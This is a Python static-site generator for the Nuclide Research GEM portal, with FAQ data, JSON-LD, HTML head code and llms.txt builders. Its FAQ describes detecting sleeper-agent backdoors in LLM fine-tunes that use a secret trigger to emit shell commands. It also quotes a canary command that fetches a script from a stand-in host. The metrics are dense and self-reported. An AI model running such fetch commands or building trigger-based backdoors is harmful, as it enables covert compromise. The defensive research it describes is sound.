            "How does GEM Voice AI & Loopback Communications (GEM Comms v2) work offline?",
            "GEM Comms v2 runs PipeWire audio (pw-record/pw-play), local Whisper ASR, Kokoro voice synthesis, and loopback video strictly on 127.0.0.1 with a loopback-only UserMedia firewall. A Halbwachs 4-state synchronous turn automaton (S0_IDLE -> S1_LISTEN -> S2_THINK -> S3_SPEAK) enforces instant O(1) PREEMPT barge-in, renders a live PCM RMS waveform, seals SHA-384 transcripts + 0-token AI JSON packets, and pairs with Entry 025 Audio VPIN (0.9588 AUROC, 1.0000 on silence traps) so Band 14 and GETS/WPS channels stay clear.",
        ),
        (
            "How does GEM complement CISA Cyber Hygiene and enterprise DevSecOps?",
            "CISA Cyber Hygiene provides no-cost external vulnerability scanning for federal, state, local, and critical-infrastructure perimeters. GEM audits the local AI layer inside that perimeter: zero-token GGUF and pickle file screening, 1.0000 AUROC live backdoor detection, 100% Dominator CLR shell containment, GUARD.ACC loopback port checks, and offline Executive PDF plus SARIF 2.1.0 CI reports.",
        ),
        (
            "Can any static prompt test prove an untrusted open-weight fine-tune has zero backdoors?",
            "No. Goldwasser et al. (FOCS 2022) and Operational Metacognition Theorem 1 (gamma_ID = 0) show that an unguessable secret nonce trigger need never activate during pre-deployment testing (Counterexample F30). That is why gem-dashboard vet pairs 0-token static scanning and trigger fuzzing with live zero-trigger Cross-Family Tool VPIN and a pre-execution Dominator CLR firewall.",
        ),
        (
            "What happens if an attacker uses a secret trigger that was never in the fuzzer dictionary?",
            "In Entry 029, pre-deployment fuzzing predicted 0% of the withheld secret nonce XK-9417-ORBIT (F30). The moment the sleeper emitted its unauthorized shell command live, Layer 3 Cross-Family Tool VPIN caught 9/9 (100%, AUROC 1.0000, 0 benign false alerts) and Layer 4 Dominator CLR blocked 9/9 (100%) before host execution.",
        ),
        (
            "Did Entry 029 upload any poisoned weights or run real attack payloads?",
            "No. All sandboxed test commands were strictly inert RFC 2606 .invalid canaries (curl https://canary.invalid/noop.sh, never executed on the host). Every temporary sandboxed model was deleted from Ollama and disk immediately after sealing the numerical JSON receipts.",
        ),
        (
            "How do I vet a community GGUF or Ollama fine-tune on my own machine?",
            "Install GEM v2.7.0 from LLM-Research-Dashboard and run gem-dashboard vet --demo --json for the offline 4-layer replay, or run gem-dashboard vet --candidate your-finetune:latest --base base-model:latest --peers gemma4:e4b,qwen3.5:4b,ministral-3:8b against local trusted base models.",
        ),
    ],
    "research": [
        (
            "How are experiments in Operational-Metacognition-Research verified?",
            "Every entry locks hypotheses, frozen tau = 0.12 thresholds, and model rosters in git before execution. Failed hypotheses and 43 counterexample families (F1-F43c) stay in the record, and python3 reproduce_results.py recomputes every table straight from sealed JSON files verified by SHA384SUMS.txt.",
        ),
        (
            "Are Operational Metacognition Research and GEM clinical or agency-endorsed products?",
            "No. Zero items are sold on www.nuclide-research.com, all tools enforce non-clinical computational research invariants (advisory_only=True, clinical_action_authorized=False, cure_claim=False, wet_lab_validation_required=True, sentience_claimed=False), and federal Band 14 / CISA Cyber Hygiene compatibility notes do not imply endorsement or accreditation by AT&T, FirstNet, CISA, ITDRC, or FEMA.",
        ),
    ],
}


class Ctx:
    def __init__(self, depth: int) -> None:
        self.depth = depth
        self.up = "../" * depth

    def page(self, slug: str) -> str:
        prefix = self.up or "./"
        return prefix if slug == "home" else f"{prefix}{slug}/"

    def asset(self, rel_path: str) -> str:
        return f"{self.up}{rel_path}"


def esc(s: str) -> str:
    return html.escape(s, quote=True)


def safe_jsonld(obj: object) -> str:
    return json.dumps(obj, indent=2, ensure_ascii=False).replace("</script", "<\\/script").replace("</SCRIPT", "<\\/SCRIPT")


def build_route_jsonld(slug: str, title: str, desc: str, today: str) -> dict:
    page_url = f"{CANON_WWW}/" if slug == "home" else f"{CANON_WWW}/{slug}/"
    graph: list[dict[str, object]] = [
        {
            "@type": "Organization",
            "@id": f"{CANON_WWW}/#organization",
            "name": "Nuclide Research |||",
            "alternateName": "Nuclide Research",
            "url": f"{CANON_WWW}/",
            "sameAs": [f"{PAPERS_HUB}/", HF_ORG, "https://x.com/nicholasplus"],
        },
        {
            "@type": "Person",
            "@id": f"{CANON_WWW}/#person",
            "name": "Nicholas Michael Kloster",
            "url": f"{CANON_WWW}/",
            "sameAs": ["https://x.com/nicholasplus", f"{PAPERS_HUB}/"],
            "affiliation": {"@id": f"{CANON_WWW}/#organization"},
        },
        {
            "@type": "WebSite",
            "@id": f"{CANON_WWW}/#website",
            "name": "Nuclide Research |||",
            "alternateName": "Nuclide Research",
            "url": f"{CANON_WWW}/",
            "publisher": {"@id": f"{CANON_WWW}/#organization"},
        },
        {
            "@type": "CollectionPage",
            "@id": f"{PAPERS_HUB}/#library",
            "name": "Nuclide Research Publications Library (48 Technical Papers)",
            "description": "48 peer-style technical papers, 160+ machine-checked proofs, and narrated audio overviews published by Nuclide Research.",
            "url": f"{PAPERS_HUB}/",
            "isAccessibleForFree": True,
            "publisher": {"@id": f"{CANON_WWW}/#organization"},
        },
    ]

    if slug == "gem":
        graph.append({
            "@type": "SoftwareApplication",
            "@id": f"{CANON_WWW}/#gem",
            "name": "GEM",
            "softwareVersion": "2.11.0",
            "applicationCategory": "DeveloperApplication",
            "operatingSystem": "Linux, macOS, Windows",
            "isAccessibleForFree": True,
            "license": "https://www.gnu.org/licenses/gpl-3.0.en.html",
            "dateModified": today,
            "url": page_url,
            "downloadUrl": GEM_SOURCE_TGZ,
            "author": {"@id": f"{CANON_WWW}/#person"},
            "publisher": {"@id": f"{CANON_WWW}/#organization"},
            "description": desc,
        })
        graph.append({
            "@type": "ScholarlyArticle",
            "@id": f"{CANON_WWW}/#bicameral-llm-os",
            "name": "Bicameral Synchronous Control & Quantization Cliffs for Hardware-Isolated Local LLM Operating Systems",
            "headline": "Bicameral Synchronous Control & Quantization Cliffs for Hardware-Isolated Local LLM Operating Systems",
            "datePublished": "2026-12-27",
            "dateModified": today,
            "author": {"@id": f"{CANON_WWW}/#person"},
            "publisher": {"@id": f"{CANON_WWW}/#organization"},
            "isPartOf": {"@id": f"{PAPERS_HUB}/#library"},
            "url": f"{PAPERS_HUB}/bicameral-llm-os/",
            "sameAs": [BICAMERAL_PAPER_REPO, HF_BICAMERAL_LORA],
            "isAccessibleForFree": True,
        })
    else:
        graph.append({
            "@type": "ScholarlyArticle",
            "@id": f"{CANON_WWW}/#conformal-llm-routing",
            "name": "Conformal Risk Control for Black-Box LLM Routing over Static Program-Analysis Graphs",
            "headline": "Conformal Risk Control for Black-Box LLM Routing over Static Program-Analysis Graphs",
            "datePublished": "2026-12-23",
            "dateModified": today,
            "author": {"@id": f"{CANON_WWW}/#person"},
            "publisher": {"@id": f"{CANON_WWW}/#organization"},
            "isPartOf": {"@id": f"{PAPERS_HUB}/#library"},
            "url": f"{PAPERS_HUB}/conformal-llm-routing/",
            "isAccessibleForFree": True,
        })
        graph.append({
            "@type": "ScholarlyArticle",
            "@id": f"{CANON_WWW}/#bicameral-llm-os",
            "name": "Bicameral Synchronous Control & Quantization Cliffs for Hardware-Isolated Local LLM Operating Systems",
            "headline": "Bicameral Synchronous Control & Quantization Cliffs for Hardware-Isolated Local LLM Operating Systems",
            "datePublished": "2026-12-27",
            "dateModified": today,
            "author": {"@id": f"{CANON_WWW}/#person"},
            "publisher": {"@id": f"{CANON_WWW}/#organization"},
            "isPartOf": {"@id": f"{PAPERS_HUB}/#library"},
            "url": f"{PAPERS_HUB}/bicameral-llm-os/",
            "sameAs": [HF_BICAMERAL_LORA],
            "isAccessibleForFree": True,
        })
        graph.append({
            "@type": "WebPage",
            "@id": f"{page_url}#page",
            "name": title,
            "description": desc,
            "url": page_url,
            "dateModified": today,
            "isPartOf": {"@id": f"{CANON_WWW}/#website"},
            "mainEntity": {"@id": f"{CANON_WWW}/#conformal-llm-routing"},
        })

    faqs = GEO_FAQS.get(slug)
    if faqs:
        graph.append({
            "@type": "FAQPage",
            "@id": f"{page_url}#faq",
            "mainEntity": [
                {"@type": "Question", "name": q, "acceptedAnswer": {"@type": "Answer", "text": a}}
                for q, a in faqs
            ],
        })
    return {"@context": "https://schema.org", "@graph": graph}


SOCIAL_CARDS = {
    "home": (
        "og-image-1200x630.png",
        "Nuclide Research ||| GEM: A Research Facility for AI and Human, promoting your AI Assistant to Collaborator, Partner, Colleague, and Research Scientist across Inspect, Operate, and Secure instruments",
    ),
    "research": (
        "og-research-1200x630.png",
        "Nuclide Research ||| GEM Research Benchmarks social card rendered inside GEM Graph Gallery: 48 published papers, 82 SymPy proofs (160+ total), 62 tested models, and Entries 001 to 040",
    ),
    "gem": (
        "og-gem-1200x630.png",
        "Nuclide Research ||| GEM-47 & GEM Studio social card showing Adapt, Advance, Surpass, 47 KB GEM Core-47 safety kernel on x86 and ARM64, 36 native apps, and 4-layer gem-dashboard vet security",
    ),
}


def render_repo_page(slug: str, path: str, active_nav: str, title: str, desc: str, today: str) -> str:
    from gem47_site_renderer import render_gem47_body

    depth = path.count("/")
    ctx = Ctx(depth)
    up = ctx.up
    canon = f"{CANON_WWW}/{'' if slug == 'home' else slug + '/'}"
    og_file, og_alt = SOCIAL_CARDS.get(slug, SOCIAL_CARDS["home"])
    og_img_url = f"{CANON_WWW}/{og_file}?v=20261230a"
    jsonld_str = safe_jsonld(build_route_jsonld(slug, title, desc, today))
    initial_tab, gem47_body = render_gem47_body(slug, up, ENTRIES, COUNTEREXAMPLES, MODELS)

    lcp_by_slug = {
        "home": "gem-facility-home.webp",
        "gem": "gem-three-column.webp",
        "research": "gem-chart-science-tomography.webp",
    }
    lcp_img = lcp_by_slug.get(slug, "gem-facility-home.webp")

    head = (
        f'<!DOCTYPE html>\n<html lang="en" data-theme="editorial" data-surface="gemma-dark" data-page="{esc(slug)}" data-initial-tab="{esc(initial_tab)}" data-asset-prefix="{esc(up)}">\n<head>\n'
        '  <meta charset="utf-8">\n'
        '  <meta name="viewport" content="width=device-width, initial-scale=1">\n'
        '  <meta name="color-scheme" content="dark">\n'
        '  <meta name="theme-color" content="#0B0B0D">\n'
        '  <meta name="author" content="Nicholas Michael Kloster">\n'
        f'  <meta http-equiv="Content-Security-Policy" content="{REPO_CSP}">\n'
        f'  <meta name="zoe-constitutional" content="{CONSTITUTIONAL}">\n'
        f'  <meta name="description" content="{esc(desc)}">\n'
        f"  <title>{esc(title)}</title>\n"
        f'  <link rel="canonical" href="{canon}">\n'
        f'  <link rel="preload" href="{up}assets/fonts/google-sans-flex.woff2" as="font" type="font/woff2" crossorigin>\n'
        f'  <link rel="preload" href="{up}assets/screenshots/{lcp_img}" as="image" fetchpriority="high">\n'
        f'  <link rel="alternate" type="text/plain" title="LLMs.txt" href="{up}llms.txt">\n'
        f'  <link rel="alternate" type="text/plain" title="LLMs-Full.txt" href="{up}llms-full.txt">\n'
        '  <meta property="og:site_name" content="Nuclide Research |||">\n'
        '  <meta property="og:type" content="website">\n'
        f'  <meta property="og:title" content="{esc(title)}">\n'
        f'  <meta property="og:description" content="{esc(desc)}">\n'
        f'  <meta property="og:url" content="{canon}">\n'
        f'  <meta property="og:image" content="{og_img_url}">\n'
        '  <meta property="og:image:type" content="image/png">\n'
        '  <meta property="og:image:width" content="1200">\n'
        '  <meta property="og:image:height" content="630">\n'
        f'  <meta property="og:image:alt" content="{esc(og_alt)}">\n'
        '  <meta name="twitter:card" content="summary_large_image">\n'
        '  <meta name="twitter:site" content="@nicholasplus">\n'
        f'  <meta name="twitter:title" content="{esc(title)}">\n'
        f'  <meta name="twitter:description" content="{esc(desc)}">\n'
        f'  <meta name="twitter:image" content="{og_img_url}">\n'
        f'  <meta name="twitter:image:alt" content="{esc(og_alt)}">\n'
        f'  <link rel="icon" href="{up}favicon.ico" sizes="48x48">\n'
        f'  <link rel="icon" type="image/png" sizes="32x32" href="{up}favicon-32x32.png">\n'
        f'  <link rel="icon" type="image/png" sizes="16x16" href="{up}favicon-16x16.png">\n'
        f'  <link rel="icon" type="image/svg+xml" href="{up}favicon.svg">\n'
        f'  <link rel="apple-touch-icon" href="{up}apple-touch-icon.png">\n'
        f'  <link rel="manifest" href="{up}site.webmanifest">\n'
        f'  <link rel="stylesheet" href="{up}luxury.css">\n'
        f'  <script type="application/ld+json">\n{jsonld_str}\n  </script>\n'
        f'  <script src="{up}assets/nuclide-app.js" defer></script>\n'
        "</head>\n"
    )
    return f"{head}<body>\n{gem47_body}\n</body>\n</html>\n"


def write_sitemap(today: str) -> None:
    urls = []
    for slug, _path, _nav, _title, _desc in PAGES:
        loc = f"{CANON_WWW}/" + ("" if slug == "home" else f"{slug}/")
        urls.append(
            f"  <url>\n    <loc>{loc}</loc>\n    <lastmod>{today}</lastmod>\n"
            "    <changefreq>weekly</changefreq>\n    <priority>1.00</priority>\n  </url>"
        )
    (REPO_ROOT / "sitemap.xml").write_text(
        '<?xml version="1.0" encoding="UTF-8"?>\n<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">\n'
        + "\n".join(urls)
        + "\n</urlset>\n",
        encoding="utf-8",
    )


def _build_llms_txt(today: str) -> str:
    entry_lines = [
        f"- Entry {eid}: {title} ({date_str}; {metric})"
        for eid, title, date_str, _grp, metric, _rel_path in ENTRIES
    ]
    lines = [
        "# Nuclide Research ||| · GEM: A Research Facility for AI and Human",
        "",
        "> A shared lab for AI & you. GEM promotes your AI Assistant to AI Research Collaborator, AI Research Partner, AI Research Colleague, and AI Research Scientist across 36 native workstation apps, GEM Browser, Lume voice, 12 zero-swap local models, and optional GEM Core-47 air-gapped isolation. Backed by Operational Metacognition Research (v2.23.0, 48 published papers) by Nicholas Michael Kloster. Advisory computational research and developer tooling only.",
        "",
        f"- Last Updated: {today}",
        f"- Canonical Portal (100% Free & Open Source, GNU GPL v3.0): {CANON_WWW}/",
        f"- Public GitHub Account (65/65 Public Repos): https://github.com/Nicholas-Michael-Kloster",
        f"- GEM Source Repository (GPL-3.0): {GEM_REPO}",
        f"- GEM Core-47 AI & GEM OS v2.0 / RV64I Silicon RTL (GPL-3.0): {CORE47_REPO}",
        f"- Nuclide Workbench (GPL-3.0): {WORKBENCH_REPO}",
        f"- Operational Metacognition Research Data (Entries 001-051): {OMR_REPO}",
        f"- Direct Presentation Team Clean-Room Source (C99 AES+VDI + Python PT v2 + Zoe PT v1): {PT_SOURCE_TGZ}",
        f"- Direct Original GEM / FreeGEM Verified GPL-2.0 Archive (35 Caldera/FreeGEM Packages): {ORIGINAL_GEM_GPL_TGZ}",
        f"- Direct OMR Research Data Archive (Entries 001-051, 140 Evidence Files, 37 Proofs): {OMR_DATA_TGZ}",
        f"- Direct GEM Source Archive: {GEM_SOURCE_TGZ}",
        f"- Direct Core-47 AI Source Archive: {CORE47_SOURCE_TGZ}",
        f"- Direct Nuclide Workbench Offline Bundle: {WORKBENCH_TGZ}",
        f"- SHA-384 Verification Manifest (All Downloads): {DOWNLOADS_SUMS}",
        f"- Sample Executive Audit PDF (SHA-384 Verified): {SAMPLE_AUDIT_PDF}",
        f"- Publications Library (48 Technical Papers & Audio Overviews): {PAPERS_HUB}/",
        f"- Hugging Face Hub (9 Public Datasets + 4 Open-Weight GGUF Models): {HF_ORG}",
        f"- Contact: {CONTACT_NICHOLAS}",
        f"- Constitutional Invariants: {CONSTITUTIONAL}",
        "",
        "## Portal Routes (Unified 5-Tab GEM-47 Experience) - Adapt, Advance, Surpass",
        f"- [GEM]({CANON_WWW}/): GEM: A Research Facility for AI and Human (a shared lab for AI & you) across 4 calm editorial bands: interactive live GEM Research Facility, 4 shared research rooms, 47.8 KB Core-47 Technical OS spec, and 36-App Spatial Library spotlight.",
        f"- [Benchmarks]({CANON_WWW}/research): Full-width switchable 62-model cross-domain and 2-bit PTQ charts, 48-paper Publications Library & Audio Overviews hub, OMR Entry 051 Live Intel Iris Xe GPU Bandpass Pre-Culling & Sovereign GEM VDI 3.1 (fsmgdos-nvdi-metacog 948defb, OMR 5811bdb, LLM-Research-Dashboard 95d2e8f: 18.87x Early-Z / 98.79% cull & 21.84x compute indirect / 99.16% cull at 1024x1024 with 0.0 px diff across 0/1,048,576 pixels, 39.12x parallel subgroupBallot+bitCount GPU Lebesgue compute at 1,048,576 Q15 elements in 0.4785 ms / 2,191.3 Melem/s with 0-LSB ZoeCard INS 0x03 parity 12453 & 17588, 31 new freestanding zero-libc C99 GEM VDI 3.1 symbols in libgem_vdi.so at nm -u == 0, bss == 0, 80,556 B / 81,920 B, 40/40 VDI tests, and 8/8 SymPy 1.14.0 proofs), CERN HCI & Operational Metacognition 12-Track + Bucket-2 Deep Forensics Hardware Suite (1,464-HDL CERN files / 1,309 VHDL / 13,342 std_logic signals / 11-signal VHDL forensic triage: 6 TRUE dead-branch bugs incl. lcb_decoder.vhd::k3_in_progress vs 5 honest FPs: 4 if-generate port maps + 1 POR one-shot, + 8 unguarded resets; 13/13 cumulative live Icarus Verilog hardware proofs combining 8/8 base K3/SPECS/ALICE DDL FECTRL 0xC4 pre(arm) with 5 Bucket-2 proofs: deskew_64b66b.vhd::deskew_lost, ttc_decode_wrapper_felig.vhd::rst_TTCtoHost, lcb_frame_sync.vhd::lock_count_clr, cmd_top_v2.vhd::prearm_reg, data_inproc.vhd::event_next_frag; wireshark_strobe_delay.txt.gz 212,418 Ethernet / 212,412 HSIO 0x8765 / 108,640 byte-slip frames at 1.39e-17 quadrature err & wireshark_funny_packet_5740.pcap MAC-demux 300 -> 0 gaps with Delta A_0.12 = -1 & Delta Phi_4 = +0.1498; 137-row Xilinx ILA 8b/10b ODS, 776,012-line 2009 ROOT log Phi_4=0.9998, 8-slide 2010 Stavelet PPTX, 747 hardware/mechanical files 1,480.28 MiB; 1,294 ITSDAQ .bit bitstreams 2008-2026 across 8 Xilinx parts, 41 LTX/CDC hubs with 1,407 probes / 40 writable VIO, 32 FELIX builds 26 timing-failed vs 6 met, 21 ABCN captures 420 chips / 53,760 strips 290 OK / 60 multi-modal / 70 abstain, 7 CERN firmware ELFs + 422 EMP rootfs ELFs -> Core47 BAR0 0x44524931, 6-slide CERNHCI.PTP & 16-slide CERNALL.PTP across 15 verified findings, LLM-Research-Dashboard 39c716c, cern-operational-metacognition v1.0.0 release, and zero-PII nuclide-cern-diagnostics-kit-v1.0.tar.gz verify_all.sh PASS; offline computational research only, 0 live LHC contact), OMR Vault P1 Suite Entries 045-048 (Operational-Metacognition-Research c3d9066, 20/20 pytest PASS, Vault P1 #4/#5/#13/#17 DONE: Entry 045 Sycophancy SWR cuts right-to-wrong flips 32.1% -> 0.0% p=7.63e-6, +17.5 pp pooled acc, F45a; Entry 046 Zero-Execution Bug Radar AUROC 0.780, Top-6 100%, Top-10 90% 1.705x lift, H46.2 falsified & F46a-b; Entry 047 VLM Blind-Guess G_pair cuts masked false accepts 43.3% -> 0.0% Fisher p=4.64e-5, D_JS AUROC 1.0000, VLM-24 & F47a-c; Entry 048 Bad Weights Forensics 4/4 lineage under 304-neuron permutation, rank-1 SVD ablation ASR 100% -> 0% p=1.24e-60, D_K AUROC 1.0000, F48a-b), Hardware-to-Diagnostics 4-Layer X-Ray verification (CERN ATLAS ITk / FELIX 8b/6b 544/544 1-bit caught vs 1,056/1,088 97.06% 2-bit alias, coprime 24-link FLINT A_0.03 18/24 -> 24/24, Fubini <= 1.11e-16, 0.0 MCP parity, 53/53 pytest, 580/580 SHA384SUMS.txt, C99 VDI 3.1 + EXPOXRAY.PTP; synthetic collider twin not live LHC operational data), Five-Pillar Frontier Systems Suite (GEM-Zero, DRI-Bench, SyncGEM, HexNet-DRI, GEM-Proof; 44/44 PASS, 100% bench-all), 62-model searchable registry, 40 pre-registered entries (001-040), 43 counterexample families (F1-F43c), and 82 SymPy proofs (THM-80..82) with 0 external GitHub redirects.",
        f"- [Features]({CANON_WWW}/gem): 47 KB hardware-isolated x86 and ARM64 safety kernel (12/12 hardware self-test, 4.6 ms on Google Pixel 7 ARM64, 0 B heap), Native Linux GTK3, macOS Universal Swift, and Windows C# WPF workbench (v2.11.0 GNU GPL v3.0: 0.38 us runtime gate, 12 zero-swap local models, Native CERN HCI 8-layer detector & FLINT 24-link console on :8774 with 12-track + Bucket-2 offline CERN hardware verification (1,464 HDL, 11-signal VHDL forensic triage 6 TRUE / 5 FPs, 13/13 cumulative live Icarus RTL proofs incl. 5 Bucket-2 proofs in LLM-Research-Dashboard 39c716c & cern-operational-metacognition v1.0.0, 212,418 strobe frames, 137-row ILA ODS, 776,012-line ROOT log Phi_4=0.9998, 8-slide 2010 Stavelet PPTX, 747 hardware/mechanical files 1,480.28 MiB, 1,294 .bit, 41 LTX, 32 FELIX, 420 ABCN chips, 7+422 ELFs -> Core47 BAR0 0x44524931, CERNHCI.PTP / CERNALL.PTP, nuclide-cern-diagnostics-kit-v1.0.tar.gz verify_all.sh PASS) plus 4-layer hardware-to-diagnostics X-ray verification, dual-revision FELIX 8b/6b parity, coprime FLINT DMA de-aliasing, C99 VDI 3.1 + 4-slide EXPOXRAY.PTP deck, 53/53 pytest & 580/580 SHA384SUMS.txt verified, Interactive Accessible Volume Visual Workbench O:\\A_TAU_VIZ v2.0 on :8774 (17/17 pytest, 6/6 Chromium E2E, live cross-family D_K=0.1135 + 2-channel LCB 8b/6b voter, :8080 Eq. 5 token-knockout 2D NMK 0.5560->0.5122, exact Capped-Tsallis KKT 0.0 / Fubini <=2.22e-16, drag FEPIA simplex fragility radii, 4,160 B shared-mmap BAR0 + flock WAL, 8-slide ATAVIZ.PTP deck, 48 FreeGEM source archives), Claire v1 K=5 Riemannian Karcher SLERP isotope fusion at 97.0/100, atau-proxy 3-pane HUD 11/11 tests, companion security suite spectral/VisorBishop/VisorGraph/visorbait 30/30 tests, Presentation Team v2.0 cockpit, loopback GEM Comms v2 voice/video cockpit, GEM Tracking 8-band RF waterfall + 2D anomaly matrix A_tau(phi), 100% unlocked GNU GPL v3.0 open source with zero paywall, 60-second quickstart gem-dashboard os-llm --quickstart, 63,766 ev/s SQLite WAL, 31 native GEM visuals). Independent software; not endorsed by or affiliated with AT&T, FirstNet, CISA, ITDRC, or FEMA.",
        "",
        f"- [Original GEM & Kildall Library]({CANON_WWW}/#heritage): Dedicated tribute to Gary Arlen Kildall (developer of GEM, Feb 28, 1985) and Dorothy Gene McEwen Kildall (co-founder of Digital Research), featuring a searchable 42-volume GEM & GSX Reference Library led by Book #01 Programmer's Guide to GEM (Philip Balma & William Fitler, Sybex 1986), clean-room Presentation Team source, and 35 verified GPL-2.0 Caldera/FreeGEM original GEM source packages.",
        "",
        "## Publications Library (48 Technical Papers & Audio Overviews)",
        f"- [Full Publications Library (48 Searchable PDFs)]({PAPERS_HUB}/): Google Scholar citable catalog with BibTeX and 160+ machine-checked proofs.",
        f"- [Conformal Risk Control for Black-Box LLM Routing (23 pp., 19 Proofs)]({PAPERS_HUB}/conformal-llm-routing/): 0.9917 AUROC without logprobs; 81:0 local transfer + 32:2 cloud transfer.",
        f"- [Bicameral Synchronous Control & Quantization Cliffs (12 pp., 6 Proofs)]({PAPERS_HUB}/bicameral-llm-os/): 94.7% abrupt cliff detection (0.9538 AUROC), 0.385 us Core-3 gate, 4.1x lower memory error.",
        f"- [Formal Verification of Bounded Safety Kernels (4 Papers, 24 Proofs)]({PAPERS_HUB}/): Machine-checked lockstep verification of 47 KB zero-heap safety kernels, deterministic schedulers, and bounded raster engines.",
        f"- [Multi-Agent Semantic Collapse & Protocol Soundness (2 Papers, 13 Proofs)]({PAPERS_HUB}/cluster-bandpass-kkt-semantic-collapse/): 0.00% multi-LLM tail leak over 300 rounds; protocol verification precision 75.6% -> 94.6%.",
        f"- [Narrated Audio Overviews]({PAPERS_HUB}/#audio-overviews): Accessible Volume uncertainty optics, Capped-Tsallis bandpass slating, and Halbwachs synchronous verification.",
        "",
        "## Pre-Registered Entries (001-051)",
        *entry_lines,
        "",
    ]
    return "\n".join(lines)


def _build_llms_full_txt(today: str) -> str:
    ce_lines = [
        f"- **{cid} (Entry {eid}) {title}:** {failure} Resolution: {res}"
        for cid, eid, _cat, title, failure, res in COUNTEREXAMPLES
    ]
    model_lines = [
        f"- **{name}** ({vendor}, {cat_lbl}, {modality}): {findings}"
        for _mid, name, vendor, _cat, cat_lbl, _accent, modality, _entries, _ces, _role, findings in MODELS
    ]
    lines = [
        "# Nuclide Research ||| Knowledge Index (llms-full.txt)",
        f"Generated: {today}",
        f"Portal: {CANON_WWW}/",
        "License: 100% Free & Open Source (GNU GPL v3.0, zero paywall)",
        "Focus: GEM-47 & GEM Studio - Adapt, Advance, Surpass",
        "Principal Researcher: Nicholas Michael Kloster",
        f"Public GitHub Repositories (65/65 Public): https://github.com/Nicholas-Michael-Kloster",
        f"GEM Source (LLM-Research-Dashboard): {GEM_REPO}",
        f"GEM Core-47 AI & GEM OS v2.0 / RV64I Silicon RTL: {CORE47_REPO}",
        f"Presentation Team Clean-Room Source Archive: {PT_SOURCE_TGZ}",
        f"Complete Research Data Archive (Entries 001-051): {OMR_DATA_TGZ}",
        f"SHA-384 Downloads Manifest: {DOWNLOADS_SUMS}",
        f"Sample Executive Audit PDF: {SAMPLE_AUDIT_PDF}",
        f"Publications Library (48 Papers & Audio Overviews): {PAPERS_HUB}/",
        f"Hugging Face Hub (18 Datasets, 4 GGUF Models, Live GEM Space https://huggingface.co/spaces/Frontal-Lobe/gem-workbench): {HF_ORG}",
        f"Contact: {CONTACT_NICHOLAS}",
        f"Constitutional Invariants: {CONSTITUTIONAL}",
        "",
        "## 1. Core Verified Empirical Discoveries (v2.23.0)",
        "- GEM Storage Inside Presentation Team (LLM-Research-Dashboard c8f74ae, 5/5 SymPy Theorems S1-S5, 40/40 pytest PASS): Native GEM Storage app (`storage`) embedded directly inside Presentation Team (Slide 08 in GemInsidePresentationTeamShell, Slide 11 in AgentGemPtShell, isolated C99 AES+VDI window STORAGPT.PTP, and Rome OS S:\\STORAGE) backed by a freestanding zero-libc C99 kernel (`libdri_gem_storage.so`, 4,158 B .text, nm -u == 0, bss == 0, ASan/UBSan clean) implementing Gear-hash FastCDC (17/18 shift-matched chunks), Q12 Shannon empirical entropy H_0(X), Kloster byte-simplex A_tau/Phi_4, GEM PackBits RLE (64x lossless), and a 0x53 CAS TLV `.PTP` archive packer/validator. Live 4-way empirical lab proves both Shannon's honest lower bound (recursive `.PTP` nesting d=1..8 on H_0=7.9863 bits/byte data grows monotonically from 33,384 B to 38,227 B by framing overhead) and real storage multipliers: 8,096x VDI `.PTS` vector compactness vs 4K ARGB32 (4,098 B vs 33.18 MB), 8.303x FastCDC+codec inside valid 1990 `.PTP` archives (bit-exact SHA-384 roundtrip), and unified multi-tier pooling with verified `.gemstub.json` cold-tier offload stubs (advisory_only=True).",
        f"- Publications Library & Audio Overviews: {PAPERS_HUB}/ hosts 48 searchable technical papers, 160+ machine-checked SymPy and Halbwachs proofs, Google Scholar citation metadata, and 3 narrated audio overviews (Accessible Volume uncertainty optics, Capped-Tsallis bandpass slating, Halbwachs synchronous verification).",
        "- Five-Pillar Frontier Systems Suite (GEM-Zero, DRI-Bench, SyncGEM, HexNet-DRI, GEM-Proof): Clean-room composable suite built on a 15-bit integer VDI display-list compiler (0..32767 NDC), Access Manager B-tree with SHA-384 chaining, Halbwachs pre(state)/never/WATCHING observers, and Operational Metacognition (A_tau, Phi_4, Theorem 15 D_K). Verified 44/44 unit & integration tests PASS, 100% bench-all (ALL_PASS: True), 67/67 clean-room CSP checks, and 5/5 live browser canvases (0 errors): GEM-Zero (0.0% prompt-injection ASR 12/12 blocked, 10.19x token reduction, 8/8 ambiguous holds), DRI-Bench (357/357 100% deterministic multi-ISA tasks across 339 MZ records + GEM.EXE 0x00bf18 INT 0xEF trampoline trace), SyncGEM (EVB priority kernel 0..255, 3.40 ms mean tick, Halbwachs I1..I5 hud_mode == ctrl_mode on non-certified 100 Hz 6-DOF research plant, flight_control_authorized=False), HexNet-DRI (5-byte authenticated mesh + ChaCha20-Poly1305/Ed25519/HKDF-SHA256 + Theorem 15 D_K=0.4185 Byzantine isolation, 100% tamper & replay rejection), and GEM-Proof (.vdi-proof self-verifying vector scientific figures catching +1 NDC vertex tamper & receipt forgery with 0 <ellipse> tags).",
        "- Hardware-to-Diagnostics 4-Layer X-Ray Verification (CERN ATLAS ITk / FELIX 8b/6b, Operational Metacognition & C99 GEM VDI 3.1): Combines dual-revision LCB 8b/6b HDL parity (2016 recovered-hdl vs 2017-2022 production FELIX/FELIG) with strict K0 -> K1 frame ordering and automatic A_tau(p) revision disambiguation (ANSWER / GATHER_MORE / ABSTAIN); exhaustive 68-symbol DC-balanced audit catching 544/544 (100.0%) 1-bit wire flips while quantifying 1,056/1,088 (97.06%) weight-4-preserving 2-bit silent aliases (including 4 Control->Control flips at bit pair (1, 4) XOR 0x12 turning K0 (0x78) <-> K3 (0x6A) in production FELIX 2017-2022); coprime 24-link FLINT DMA de-aliasing lifting 48-crossing accessible link breadth A_0.03 from 18/24 to 24/24 (Delta A_0.03 = +6, normalized entropy 0.978 -> 0.998) with 0 silicon tracker hits for unconverted neutral photons; exact sorted-knot Lebesgue K_phi(p) Fubini duality error <= 1.11e-16 and 0.0 abs error parity against zoe-metacognition MCP across Eq. 3 h_T(S), Eq. 7 2D bipartite NMK, and Theorem 15 D_K; verified 53/53 pytest PASS, 580/580 SHA384SUMS.txt verified, and bit-exact C99 GEM VDI 3.1 + 4-slide EXPOXRAY.PTP 1990 PT 2.0 vector deck. Explicit scope: synthetic collider twin is not live LHC operational data; advisory computational research only.",
